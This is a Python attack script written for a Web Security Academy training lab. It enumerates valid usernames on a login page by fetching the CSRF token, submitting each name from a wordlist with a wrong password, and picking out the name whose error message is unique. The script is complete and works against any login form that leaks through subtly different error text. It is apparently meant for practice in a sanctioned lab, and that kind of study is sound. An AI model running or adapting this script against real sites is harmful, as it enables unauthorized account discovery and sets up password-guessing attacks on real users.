#!/usr/bin/env python3
"""
Username enumeration via SUBTLY different responses (v2).

Raw response length was too noisy for this lab, so this version compares the
exact LOGIN ERROR MESSAGE text instead. The username whose error message is
unique (differs from all the others) is the valid one.

Setup: put usernames.txt (one username per line) in the same folder, then run:
    python enum_usernames.py
"""
import urllib.request, urllib.parse, urllib.error, http.cookiejar, re, ssl
from collections import Counter

BASE = "https://0a490017035d5534833905a00004000f.web-security-academy.net"  # update if the lab URL changed
PASSWORD = "wrongpass123"
TIMEOUT = 15
ctx = ssl.create_default_context()


def attempt(username):
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    )
    html = opener.open(BASE + "/login", timeout=TIMEOUT).read().decode("utf-8", "ignore")
    m = re.search(r'name=["\']?csrf["\']?\s+value=["\']([^"\']+)', html)
    data = {"username": username, "password": PASSWORD}
    if m:
        data["csrf"] = m.group(1)
    body = urllib.parse.urlencode(data).encode()
    try:
        resp = opener.open(BASE + "/login", data=body, timeout=TIMEOUT)
        return resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "ignore")


def warning(text):
    m = re.search(r'is-warning[^>]*>(.*?)</p>', text, re.S)
    return m.group(1) if m else "(no warning message found)"


def main():
    with open("usernames.txt", encoding="utf-8") as f:
        usernames = list(dict.fromkeys(u.strip() for u in f if u.strip()))

    rows = []
    for u in usernames:
        msg = warning(attempt(u))
        rows.append((u, msg))
        print(f"{u:25} -> {msg!r}")

    counts = Counter(msg for _, msg in rows)
    print("\n=== distinct error messages (count x message) ===")
    for msg, n in counts.most_common():
        print(f"  {n:4}x  {msg!r}")

    print("\n=== VALID username candidate(s) (unique message) ===")
    found = False
    for u, msg in rows:
        if counts[msg] == 1:
            print(f"  >>> {u}    {msg!r}")
            found = True
    if not found:
        print("  none found - the valid username is probably not in usernames.txt.")
        print("  Replace usernames.txt with the lab's own 'Candidate usernames' list and re-run.")


if __name__ == "__main__":
    main()
